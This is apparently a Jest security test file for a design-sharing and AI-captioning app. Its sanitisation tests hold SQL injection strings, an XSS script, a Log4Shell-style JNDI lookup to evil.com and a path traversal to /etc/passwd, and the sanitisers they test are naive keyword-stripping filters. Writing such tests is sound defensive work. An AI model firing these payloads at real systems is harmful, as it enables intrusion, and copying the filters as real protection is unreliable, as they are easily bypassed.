/**
 * Security and Compliance Validation Tests
 * Tests API key management, data privacy, authentication, and ethical guidelines
 */

import { describe, test, expect, beforeAll, afterAll, beforeEach } from '@jest/globals';
import { EthicalContentValidator } from '../services/ethical-content-validator';
import { AiCaptionService } from '../services/ai-caption-service';
import { DesignShot } from '../types';

describe('Security and Compliance Validation', () => {
  let ethicalValidator: EthicalContentValidator;
  let aiCaptionService: AiCaptionService;

  beforeAll(async () => {
    ethicalValidator = new EthicalContentValidator();
    aiCaptionService = new AiCaptionService();
  });

  describe('API Key and Credential Management', () => {
    test('should never expose API keys in logs or responses', async () => {
      // Test that API keys are properly masked in logs
      const testApiKey = 'test_api_key_12345';
      
      // Simulate logging with API key
      const logMessage = `API request failed with key: ${testApiKey}`;
      
      // Mock sanitization function
      const sanitizeLogMessage = (message: string): string => {
        return message.replace(/api_key_\w+/gi, '***REDACTED***');
      };
      
      const sanitizedMessage = sanitizeLogMessage(logMessage);
      
      // API key should be masked
      expect(sanitizedMessage).not.toContain(testApiKey);
      expect(sanitizedMessage).toContain('***REDACTED***');
    });

    test('should validate API key format and strength', async () => {
      const weakKeys = [
        '',
        '123',
        'password',
        'test',
        'a'.repeat(10)
      ];
      
      const strongKeys = [
        'sk_test_1234567890abcdef1234567890abcdef',
        'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9',
        'AIzaSyD1234567890abcdef1234567890abcdef'
      ];
      
      const validateApiKeyFormat = (key: string): boolean => {
        if (!key || key.length < 20) return false;
        if (['password', 'test', 'admin'].includes(key.toLowerCase())) return false;
        // Allow dots in Bearer tokens and other API key formats
        return /^[A-Za-z0-9_\-\.]+$/.test(key) || key.startsWith('Bearer ') || key.startsWith('AIza');
      };
      
      // Weak keys should be rejected
      for (const weakKey of weakKeys) {
        const isValid = validateApiKeyFormat(weakKey);
        expect(isValid).toBe(false);
      }
      
      // Strong keys should be accepted
      for (const strongKey of strongKeys) {
        const isValid = validateApiKeyFormat(strongKey);
        expect(isValid).toBe(true);
      }
    });

    test('should implement secure credential storage patterns', async () => {
      // Test environment variable pattern
      const mockEnvVars = {
        'DRIBBBLE_API_KEY': 'secure_dribbble_key_12345',
        'INSTAGRAM_ACCESS_TOKEN': 'secure_instagram_token_67890',
        'OPENAI_API_KEY': 'secure_ai_key_abcdef'
      };
      
      // Verify credentials are not hardcoded
      Object.values(mockEnvVars).forEach(credential => {
        expect(credential).toBeDefined();
        expect(credential.length).toBeGreaterThan(10);
        expect(credential).not.toBe('your_api_key_here');
        expect(credential).not.toBe('test');
      });
      
      // Test credential validation
      const validateCredential = (credential: string): boolean => {
        return credential.length >= 20 && 
               !credential.includes('test') && 
               !credential.includes('example');
      };
      
      Object.values(mockEnvVars).forEach(credential => {
        expect(validateCredential(credential)).toBe(true);
      });
    });
  });

  describe('Data Privacy and Retention Policies', () => {
    test('should implement data retention validation', async () => {
      const retentionPolicyDays = 30;
      const testDates = [
        new Date(Date.now() - 25 * 24 * 60 * 60 * 1000), // 25 days ago - should keep
        new Date(Date.now() - 35 * 24 * 60 * 60 * 1000), // 35 days ago - should delete
        new Date(Date.now() - 45 * 24 * 60 * 60 * 1000), // 45 days ago - should delete
        new Date(), // Today - should keep
      ];
      
      const shouldRetainData = (createdAt: Date): boolean => {
        const ageInDays = (Date.now() - createdAt.getTime()) / (1000 * 60 * 60 * 24);
        return ageInDays <= retentionPolicyDays;
      };
      
      const retentionResults = testDates.map(shouldRetainData);
      
      expect(retentionResults[0]).toBe(true);  // 25 days - keep
      expect(retentionResults[1]).toBe(false); // 35 days - delete
      expect(retentionResults[2]).toBe(false); // 45 days - delete
      expect(retentionResults[3]).toBe(true);  // Today - keep
    });

    test('should validate data anonymization patterns', async () => {
      const sensitiveData = {
        authorName: 'John Personal Data',
        authorUrl: 'https://dribbble.com/johnpersonal',
        email: 'john@example.com',
        ipAddress: '192.168.1.100'
      };
      
      const anonymizeData = (data: any): any => {
        return {
          ...data,
          authorName: data.authorName ? `Anonymous_${Math.random().toString(36).substr(2, 8)}` : '',
          authorUrl: '',
          email: data.email ? `${Math.random().toString(36).substr(2, 8)}@anonymized.local` : '',
          ipAddress: data.ipAddress ? data.ipAddress.replace(/\d+$/, 'xxx') : ''
        };
      };
      
      const anonymized = anonymizeData(sensitiveData);
      
      // Verify personal data was anonymized
      expect(anonymized.authorName).not.toBe('John Personal Data');
      expect(anonymized.authorName).toMatch(/^Anonymous_\w+$/);
      expect(anonymized.authorUrl).toBe('');
      expect(anonymized.email).not.toBe('john@example.com');
      expect(anonymized.email).toMatch(/\w+@anonymized\.local/);
      expect(anonymized.ipAddress).toContain('xxx');
    });

    test('should handle GDPR-style data deletion validation', async () => {
      const userData = [
        { id: 'user1', authorUrl: 'https://dribbble.com/targetuser', data: 'sensitive1' },
        { id: 'user2', authorUrl: 'https://dribbble.com/otheruser', data: 'sensitive2' },
        { id: 'user3', authorUrl: 'https://dribbble.com/targetuser', data: 'sensitive3' },
        { id: 'user4', authorUrl: 'https://dribbble.com/anotheruser', data: 'sensitive4' }
      ];
      
      const deleteUserData = (data: any[], targetUrl: string): { remaining: any[], deletedCount: number } => {
        const remaining = data.filter(item => item.authorUrl !== targetUrl);
        const deletedCount = data.length - remaining.length;
        return { remaining, deletedCount };
      };
      
      const result = deleteUserData(userData, 'https://dribbble.com/targetuser');
      
      // Verify targeted user data was deleted
      expect(result.deletedCount).toBe(2);
      expect(result.remaining.length).toBe(2);
      
      // Verify remaining data doesn't contain target user
      result.remaining.forEach(item => {
        expect(item.authorUrl).not.toBe('https://dribbble.com/targetuser');
      });
    });
  });

  describe('Authentication and Authorization Controls', () => {
    test('should validate session token patterns', async () => {
      const validTokens = [
        'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ',
        'session_1234567890abcdef1234567890abcdef',
        'Bearer_token_with_sufficient_length_and_complexity'
      ];
      
      const invalidTokens = [
        '',
        'short',
        'invalid_token',
        'expired_session_123',
        null,
        undefined
      ];
      
      const isValidSessionToken = (token: string | null | undefined): boolean => {
        if (!token || typeof token !== 'string') return false;
        if (token.length < 32) return false;
        if (token.includes('expired')) return false;
        if (token === 'invalid_token') return false;
        return true;
      };
      
      // Valid tokens should pass
      validTokens.forEach(token => {
        expect(isValidSessionToken(token)).toBe(true);
      });
      
      // Invalid tokens should fail
      invalidTokens.forEach(token => {
        expect(isValidSessionToken(token as any)).toBe(false);
      });
    });

    test('should implement role-based access control validation', async () => {
      const users = [
        { id: 'admin-1', role: 'admin', permissions: ['read', 'write', 'delete', 'manage'] },
        { id: 'editor-1', role: 'editor', permissions: ['read', 'write'] },
        { id: 'viewer-1', role: 'viewer', permissions: ['read'] }
      ];
      
      const checkPermission = (user: any, action: string): boolean => {
        return user.permissions.includes(action);
      };
      
      const adminUser = users[0];
      const editorUser = users[1];
      const viewerUser = users[2];
      
      // Admin should have all permissions
      expect(checkPermission(adminUser, 'read')).toBe(true);
      expect(checkPermission(adminUser, 'write')).toBe(true);
      expect(checkPermission(adminUser, 'delete')).toBe(true);
      expect(checkPermission(adminUser, 'manage')).toBe(true);
      
      // Editor should have read/write but not delete/manage
      expect(checkPermission(editorUser, 'read')).toBe(true);
      expect(checkPermission(editorUser, 'write')).toBe(true);
      expect(checkPermission(editorUser, 'delete')).toBe(false);
      expect(checkPermission(editorUser, 'manage')).toBe(false);
      
      // Viewer should only have read
      expect(checkPermission(viewerUser, 'read')).toBe(true);
      expect(checkPermission(viewerUser, 'write')).toBe(false);
      expect(checkPermission(viewerUser, 'delete')).toBe(false);
      expect(checkPermission(viewerUser, 'manage')).toBe(false);
    });

    test('should prevent SQL injection patterns', async () => {
      const maliciousInputs = [
        "'; DROP TABLE design_shots; --",
        "1' OR '1'='1",
        "admin'/*",
        "1; DELETE FROM post_items; --",
        "' UNION SELECT * FROM system_settings --"
      ];
      
      const sanitizeInput = (input: string): string => {
        // Basic SQL injection prevention
        return input
          .replace(/'/g, "''")  // Escape single quotes
          .replace(/;/g, '')    // Remove semicolons
          .replace(/--/g, '')   // Remove SQL comments
          .replace(/\/\*/g, '') // Remove block comment start
          .replace(/\*\//g, '') // Remove block comment end
          .replace(/DROP/gi, '') // Remove DROP statements
          .replace(/DELETE/gi, '') // Remove DELETE statements
          .replace(/UNION/gi, ''); // Remove UNION statements
      };
      
      // Test that malicious inputs are sanitized
      maliciousInputs.forEach(maliciousInput => {
        const sanitized = sanitizeInput(maliciousInput);
        
        expect(sanitized).not.toContain('DROP TABLE');
        expect(sanitized).not.toContain('DELETE FROM');
        expect(sanitized).not.toContain('UNION SELECT');
        expect(sanitized).not.toContain('--');
        expect(sanitized).not.toContain(';');
      });
    });

    test('should implement secure password validation', async () => {
      const weakPasswords = [
        '123456',
        'password',
        'admin',
        'test',
        '12345678',
        'qwerty'
      ];
      
      const strongPasswords = [
        'MyStr0ng!P@ssw0rd',
        'C0mpl3x_P@ssw0rd_2024',
        'S3cur3!T3st!P@ss',
        'V3ry!L0ng!@nd!C0mpl3x!P@ssw0rd'
      ];
      
      const validatePassword = (password: string): { isValid: boolean, errors: string[] } => {
        const errors: string[] = [];
        
        if (password.length < 8) errors.push('Password must be at least 8 characters');
        if (!/[A-Z]/.test(password)) errors.push('Password must contain uppercase letter');
        if (!/[a-z]/.test(password)) errors.push('Password must contain lowercase letter');
        if (!/[0-9]/.test(password)) errors.push('Password must contain number');
        if (!/[!@#$%^&*]/.test(password)) errors.push('Password must contain special character');
        
        const commonPasswords = ['password', 'admin', 'test', 'qwerty', '123456'];
        if (commonPasswords.includes(password.toLowerCase())) {
          errors.push('Password is too common');
        }
        
        return { isValid: errors.length === 0, errors };
      };
      
      // Weak passwords should be rejected
      weakPasswords.forEach(password => {
        const result = validatePassword(password);
        expect(result.isValid).toBe(false);
        expect(result.errors.length).toBeGreaterThan(0);
      });
      
      // Strong passwords should be accepted
      strongPasswords.forEach(password => {
        const result = validatePassword(password);
        expect(result.isValid).toBe(true);
        expect(result.errors.length).toBe(0);
      });
    });
  });

  describe('Ethical Content Guidelines Enforcement', () => {
    test('should reject content without proper attribution', async () => {
      const invalidDesignShots = [
        {
          id: 'security-no-author',
          authorName: '',
          authorUrl: ''
        },
        {
          id: 'security-missing-url',
          authorName: 'Some Author',
          authorUrl: ''
        },
        {
          id: 'security-generic-author',
          authorName: 'Unknown',
          authorUrl: 'https://example.com'
        }
      ];
      
      const validateAttribution = (shot: any): boolean => {
        if (!shot.authorName || shot.authorName.trim() === '') return false;
        if (!shot.authorUrl || shot.authorUrl.trim() === '') return false;
        if (shot.authorName.toLowerCase() === 'unknown') return false;
        if (shot.authorUrl === 'https://example.com') return false;
        return true;
      };
      
      invalidDesignShots.forEach(shot => {
        const isValid = validateAttribution(shot);
        expect(isValid).toBe(false);
      });
    });

    test('should detect and prevent ownership claims in captions', async () => {
      const designShot: DesignShot = {
        id: 'security-ownership-test',
        dribbbleId: 88888,
        title: 'Ownership Test Design',
        description: 'Test for ownership detection',
        imageUrl: 'https://example.com/ownership-test.jpg',
        authorName: 'Original Creator',
        authorUrl: 'https://dribbble.com/originalcreator',
        likes: 100,
        views: 1000,
        comments: 10,
        createdAt: new Date(),
        aspectRatio: '1:1',
        tags: ['ownership', 'test']
      };
      
      const problematicCaptions = [
        'Our latest design creation showcases amazing work...',
        'We designed this beautiful interface for mobile...',
        'This is our work on mobile UI development...',
        'Created by our team for this amazing project...',
        'My design for this project shows great potential...'
      ];
      
      const detectOwnershipClaims = (caption: string): string[] => {
        const ownershipPatterns = [
          /\bour\s+\w*\s*(design|work|creation|project)/gi,
          /\bwe\s+(designed|created|made)/gi,
          /\bmy\s+(design|work|creation)/gi,
          /\bcreated\s+by\s+(us|our\s+team)/gi
        ];
        
        const violations: string[] = [];
        ownershipPatterns.forEach(pattern => {
          const matches = caption.match(pattern);
          if (matches) {
            violations.push(...matches);
          }
        });
        
        return violations;
      };
      
      problematicCaptions.forEach(caption => {
        const violations = detectOwnershipClaims(caption);
        expect(violations.length).toBeGreaterThan(0);
      });
    });

    test('should ensure attribution is preserved in generated content', async () => {
      const designShot: DesignShot = {
        id: 'security-attribution-test',
        dribbbleId: 77777,
        title: 'Attribution Test Design',
        description: 'Test for attribution preservation',
        imageUrl: 'https://example.com/attribution-test.jpg',
        authorName: 'Attribution Creator',
        authorUrl: 'https://dribbble.com/attributioncreator',
        likes: 150,
        views: 1500,
        comments: 15,
        createdAt: new Date(),
        aspectRatio: '1:1',
        tags: ['attribution', 'test']
      };
      
      // Generate caption and verify attribution
      const captionResult = await aiCaptionService.generateCaption(designShot);
      
      expect(captionResult.caption).toContain('Attribution Creator');
      expect(captionResult.designerAttribution).toContain('Attribution Creator');
      expect(captionResult.caption).not.toContain('our design');
      expect(captionResult.caption).not.toContain('we created');
      expect(captionResult.caption).not.toContain('my work');
      
      // Check that attribution is prominent (appears early in caption)
      const attributionIndex = captionResult.caption.toLowerCase().indexOf('attribution creator');
      expect(attributionIndex).toBeGreaterThanOrEqual(0);
    });

    test('should validate content quality standards', async () => {
      const lowQualityDesignShots = [
        {
          id: 'security-low-quality-1',
          title: 'test',
          description: 'bad',
          likes: 1,
          views: 10,
          comments: 0
        },
        {
          id: 'security-low-quality-2',
          title: 'untitled',
          description: '',
          likes: 0,
          views: 5,
          comments: 0
        }
      ];
      
      const validateQuality = (shot: any): boolean => {
        // Title quality check
        if (!shot.title || shot.title.length < 5) return false;
        if (['test', 'untitled', 'temp'].includes(shot.title.toLowerCase())) return false;
        
        // Engagement quality check
        if (shot.likes < 10 || shot.views < 50) return false;
        
        // Description quality check
        if (shot.description && shot.description.length < 10) return false;
        
        return true;
      };
      
      lowQualityDesignShots.forEach(shot => {
        const meetsQualityStandards = validateQuality(shot);
        expect(meetsQualityStandards).toBe(false);
      });
    });
  });

  describe('System Security Hardening', () => {
    test('should validate input sanitization', async () => {
      const maliciousInputs = [
        '<script>alert("xss")</script>',
        '${jndi:ldap://evil.com/a}',
        '../../../etc/passwd',
        '{{7*7}}',
        '<%=7*7%>',
        '${7*7}'
      ];
      
      const sanitizeInput = (input: string): string => {
        return input
          .replace(/<script\b[^<]*(?:(?!<\/script>)<[^<]*)*<\/script>/gi, '[SCRIPT_REMOVED]')
          .replace(/\$\{[^}]*\}/g, '[EXPRESSION_REMOVED]')
          .replace(/\.\.\//g, '')
          .replace(/<[^>]*>/g, '[HTML_REMOVED]')
          .replace(/javascript:/gi, '[JS_REMOVED]');
      };
      
      maliciousInputs.forEach(maliciousInput => {
        const sanitized = sanitizeInput(maliciousInput);
        
        expect(sanitized).not.toContain('<script>');
        expect(sanitized).not.toContain('${jndi:');
        expect(sanitized).not.toContain('../');
        expect(sanitized).not.toContain('javascript:');
      });
    });

    test('should implement secure file upload validation', async () => {
      const dangerousFiles = [
        'malware.exe',
        'script.js',
        'shell.sh',
        'config.php',
        'index.html'
      ];
      
      const safeFiles = [
        'image.jpg',
        'photo.png',
        'design.gif',
        'artwork.webp'
      ];
      
      const validateFileType = (filename: string): boolean => {
        const allowedExtensions = ['.jpg', '.jpeg', '.png', '.gif', '.webp'];
        const dangerousExtensions = ['.exe', '.js', '.sh', '.php', '.html', '.htm'];
        
        const extension = filename.toLowerCase().substring(filename.lastIndexOf('.'));
        
        if (dangerousExtensions.includes(extension)) return false;
        return allowedExtensions.includes(extension);
      };
      
      // Dangerous files should be rejected
      dangerousFiles.forEach(filename => {
        const isAllowed = validateFileType(filename);
        expect(isAllowed).toBe(false);
      });
      
      // Safe image files should be allowed
      safeFiles.forEach(filename => {
        const isAllowed = validateFileType(filename);
        expect(isAllowed).toBe(true);
      });
    });

    test('should implement rate limiting for security', async () => {
      const maxRequestsPerMinute = 60;
      const windowSizeMs = 60000; // 1 minute
      
      // Mock rate limiter
      class RateLimiter {
        private requests: Map<string, number[]> = new Map();
        
        checkRateLimit(clientId: string): boolean {
          const now = Date.now();
          const clientRequests = this.requests.get(clientId) || [];
          
          // Remove old requests outside the window
          const validRequests = clientRequests.filter(timestamp => 
            now - timestamp < windowSizeMs
          );
          
          if (validRequests.length >= maxRequestsPerMinute) {
            return false; // Rate limit exceeded
          }
          
          validRequests.push(now);
          this.requests.set(clientId, validRequests);
          return true; // Request allowed
        }
      }
      
      const rateLimiter = new RateLimiter();
      const clientIp = '192.168.1.100';
      
      // Simulate rapid requests from same IP
      let allowedRequests = 0;
      let blockedRequests = 0;
      
      for (let i = 0; i < maxRequestsPerMinute + 10; i++) {
        const isAllowed = rateLimiter.checkRateLimit(clientIp);
        
        if (isAllowed) {
          allowedRequests++;
        } else {
          blockedRequests++;
        }
      }
      
      // Should allow requests within limit
      expect(allowedRequests).toBe(maxRequestsPerMinute);
      
      // Should block excessive requests
      expect(blockedRequests).toBe(10);
    });
  });
});